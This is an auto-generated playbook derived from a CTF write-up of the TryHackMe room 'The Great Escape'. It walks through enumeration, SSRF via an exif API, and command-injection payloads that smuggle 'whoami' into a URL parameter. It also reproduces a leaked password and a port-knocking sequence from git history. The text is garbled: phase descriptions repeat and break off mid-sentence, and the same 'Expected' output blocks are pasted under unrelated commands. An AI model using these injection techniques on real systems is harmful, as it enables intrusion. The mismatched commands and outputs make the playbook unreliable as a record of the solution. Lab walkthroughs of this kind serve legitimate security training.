# The Great Escape

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-91CA2DC522B456E8`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/The-Great-Escape/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Great-Escape/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe The Great Escape room, you'll learn: Command injection, docker container escape, and more! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe The Great Escape room, you'll learn: Command injection, docker container escape, and more! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for The Great Escape and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

nmap, curl, netcat, python, strings, file, exiftool, hydra, git, docker

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan and nmap result, we have 2 ports are opened: Open Ports | Service 22 | SSH?? 80 | nginx 1.19.6

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# export RHOSTS={target_ip}      
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# rustscan --ulimit 5000 -t 2000 --range=1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh?    syn-ack ttl 62
| fingerprint-strings: 
|   GenericLines: 
|_    ug^#0dkN[K1`=>NefK`>RLK#}L4|Q
|_ssh-hostkey: ERROR: Script execution failed (use -d to debug)
80/tcp open  http    syn-ack ttl 62 nginx 1.19.6
|_http-server-header: nginx/1.19.6
| http-robots.txt: 3 disallowed entries 
|_/api/ /exif-util /*.bak.txt$
|_http-favicon: Unknown favicon MD5: 67EDB7D39E1376FDD8A24B0C640D781E
| http-methods: 
|_  Supported Methods: GET HEAD
|_http-title: docker-escape-nuxt

### analysis: HTTP on Port 80

Add a domain to /etc/hosts: (Optional, but it's a good practice to do so.) robots.txt: Something interesting in robots.txt. Photo Classroom, not sure what is it. /api/: Nothing to see here, move along... Next, by enumerating manually, I found that there is a directory called .well-known, and it has a file called security.txt. Let's use curl to send a HEAD request to /api/fl46! Found a hidden flag! /exif-util/: In here, we can see that this page is a ExifTool, and we're able to upload a file. Let

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# curl http://the-great-escape.thm/robots.txt
User-agent: *
Allow: /
Disallow: /api/
# Disallow: /exif-util
Disallow: /*.bak.txt$

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# echo "$RHOSTS the-great-escape.thm" | tee -a /etc/hosts
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# curl -I http://the-great-escape.thm/api/fl46 
HTTP/1.1 200 OK
Server: nginx/1.19.6
Date: Thu, 13 Oct 2022 12:27:59 GMT
Connection: keep-alive
flag: <REDACTED_FLAG>
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

### analysis: HTTP on Port 80 (command 2)

Add a domain to /etc/hosts: (Optional, but it's a good practice to do so.) robots.txt: Something interesting in robots.txt. Photo Classroom, not sure what is it. /api/: Nothing to see here, move along... Next, by enumerating manually, I found that there is a directory called .well-known, and it has a file called security.txt. Let's use curl to send a HEAD request to /api/fl46! Found a hidden flag! /exif-util/: In here, we can see that this page is a ExifTool, and we're able to upload a file. Let

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# curl 'http://the-great-escape.thm/api/exif?url=http://127.0.0.1;whoami'
An error occurred: 127.0.0.1;whoami
                Response was:
                ---------------------------------------
                <-- -1 http://127.0.0.1;whoami
Response : 
Length : 0
Body : (empty)
Headers : (0)

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# echo "$RHOSTS the-great-escape.thm" | tee -a /etc/hosts
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# curl -I http://the-great-escape.thm/api/fl46 
HTTP/1.1 200 OK
Server: nginx/1.19.6
Date: Thu, 13 Oct 2022 12:27:59 GMT
Connection: keep-alive
flag: <REDACTED_FLAG>
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

### analysis: HTTP on Port 80 (command 3)

Add a domain to /etc/hosts: (Optional, but it's a good practice to do so.) robots.txt: Something interesting in robots.txt. Photo Classroom, not sure what is it. /api/: Nothing to see here, move along... Next, by enumerating manually, I found that there is a directory called .well-known, and it has a file called security.txt. Let's use curl to send a HEAD request to /api/fl46! Found a hidden flag! /exif-util/: In here, we can see that this page is a ExifTool, and we're able to upload a file. Let

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# curl 'http://the-great-escape.thm/api/exif?url=http://127.0.0.1|whoami'

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# echo "$RHOSTS the-great-escape.thm" | tee -a /etc/hosts
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# curl -I http://the-great-escape.thm/api/fl46 
HTTP/1.1 200 OK
Server: nginx/1.19.6
Date: Thu, 13 Oct 2022 12:27:59 GMT
Connection: keep-alive
flag: <REDACTED_FLAG>
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

### exploitation: Initial Foothold

In the robots.txt, we can see that there is a disallow entry: Disallow: /*.bak.txt$ Maybe there is a backup of this exif API? Not /exif.bak.txt. How about /exif-util.bak.txt? Yep! It has a backup of the exif API! /exif-util.bak.txt: In the above JavaScript, we can see that our submitted URL is being sent to http://api-dev-backup:8080/exif. So, what if we parse it to /api/exif?url=? Oh! we can reach api-dev-backup:8080, which is a SSRF, or Server-Side Request Forgery vulnerability! Now, it shows

Documented artifact:
Hey guys,

Apparently leaving the flag and docker access on the server is a bad idea, or so the security guys tell me. I've deleted the stuff.

Anyways, the password is fluffybunnies123

Cheers,

Hydra

**Expected:** Exif Utils
      
        
          
            
            
              Submit
            
          
        
      
      
        
          {{ response }}
        
      
    
  

export default {
  name: 'Exif Util',
  auth: false,
  data() {
    return {
      hasResponse: false,
      response: '',
      url: '',
    }
  },
  methods: {
    async submitUrl() {
      this.hasResponse = false
      console.log('Submitted URL')
      try {
        const response = await this.$axios.$get('http://api-dev-
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─#

### exploitation: Initial Foothold (command 2)

In the robots.txt, we can see that there is a disallow entry: Disallow: /*.bak.txt$ Maybe there is a backup of this exif API? Not /exif.bak.txt. How about /exif-util.bak.txt? Yep! It has a backup of the exif API! /exif-util.bak.txt: In the above JavaScript, we can see that our submitted URL is being sent to http://api-dev-backup:8080/exif. So, what if we parse it to /api/exif?url=? Oh! we can reach api-dev-backup:8080, which is a SSRF, or Server-Side Request Forgery vulnerability! Now, it shows

Documented artifact:
commit 5242825dfd6b96819f65d17a1c31a99fea4ffb6a
Author: Hydra 
Date:   Thu Jan 7 16:48:58 2021 +0000

    fixed the dev note

commit 4530ff7f56b215fa9fe76c4d7cc1319960c4e539
Author: Hydra 
Date:   Wed Jan 6 20:51:39 2021 +0000

    Removed the flag and original dev note b/c Security

commit a3d30a7d0510dc6565ff9316e3fb84434916dee8
Author: Hydra 
Date:   Wed Jan 6 20:51:39 2021 +0000

    Added the flag and dev notes

**Expected:** Exif Utils
      
        
          
            
            
              Submit
            
          
        
      
      
        
          {{ response }}
        
      
    
  

export default {
  name: 'Exif Util',
  auth: false,
  data() {
    return {
      hasResponse: false,
      response: '',
      url: '',
    }
  },
  methods: {
    async submitUrl() {
      this.hasResponse = false
      console.log('Submitted URL')
      try {
        const response = await this.$axios.$get('http://api-dev-
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─#

### exploitation: Initial Foothold (command 3)

In the robots.txt, we can see that there is a disallow entry: Disallow: /*.bak.txt$ Maybe there is a backup of this exif API? Not /exif.bak.txt. How about /exif-util.bak.txt? Yep! It has a backup of the exif API! /exif-util.bak.txt: In the above JavaScript, we can see that our submitted URL is being sent to http://api-dev-backup:8080/exif. So, what if we parse it to /api/exif?url=? Oh! we can reach api-dev-backup:8080, which is a SSRF, or Server-Side Request Forgery vulnerability! Now, it shows

Documented artifact:
commit 5242825dfd6b96819f65d17a1c31a99fea4ffb6a
Author: Hydra 
Date:   Thu Jan 7 16:48:58 2021 +0000

    fixed the dev note

diff --git a/dev-note.txt b/dev-note.txt
new file mode 100644
index 0000000..efadf5b
--- /dev/null
+++ b/dev-note.txt
@@ -0,0 +1,9 @@
+Hey guys,
+
+Apparently leaving the flag and docker access on the server is a bad idea, or so the security guys tell me. I've deleted the stuff.
+
+Anyways, the password is fluffybunnies123
+
+Cheers,
+
+Hydra
\ No newline at end of file

commit 4530ff7f56b215fa9fe76c4d7cc1319960c4e539
Author: Hydra 
Date:   Wed Jan 6 20:51:39 2021 +0000

    Removed the flag and original dev note b/c Security

diff --git a/dev-note.txt b/dev-note.txt
deleted file mode 100644
index 89dcd01..0000000
--- a/dev-note.txt
+++ /dev/null
@@ -1,9 +0,0 @@
-Hey guys,
-
-I got tired of losing the ssh key all the time so I setup a way to open up the docker for remote admin.
-
-Just knock on ports 42, 1337, 10420, 6969, and 63000 to open

**Expected:** Exif Utils
      
        
          
            
            
              Submit
            
          
        
      
      
        
          {{ response }}
        
      
    
  

export default {
  name: 'Exif Util',
  auth: false,
  data() {
    return {
      hasResponse: false,
      response: '',
      url: '',
    }
  },
  methods: {
    async submitUrl() {
      this.hasResponse = false
      console.log('Submitted URL')
      try {
        const response = await this.$axios.$get('http://api-dev-
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Great-Escape]
└─#

### analysis: Rooted

root.txt:

Documented artifact:
/ # cat /mnt/share/root/flag.txt 
Congrats, you found the real flag!

<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/The-Great-Escape/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Great-Escape/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
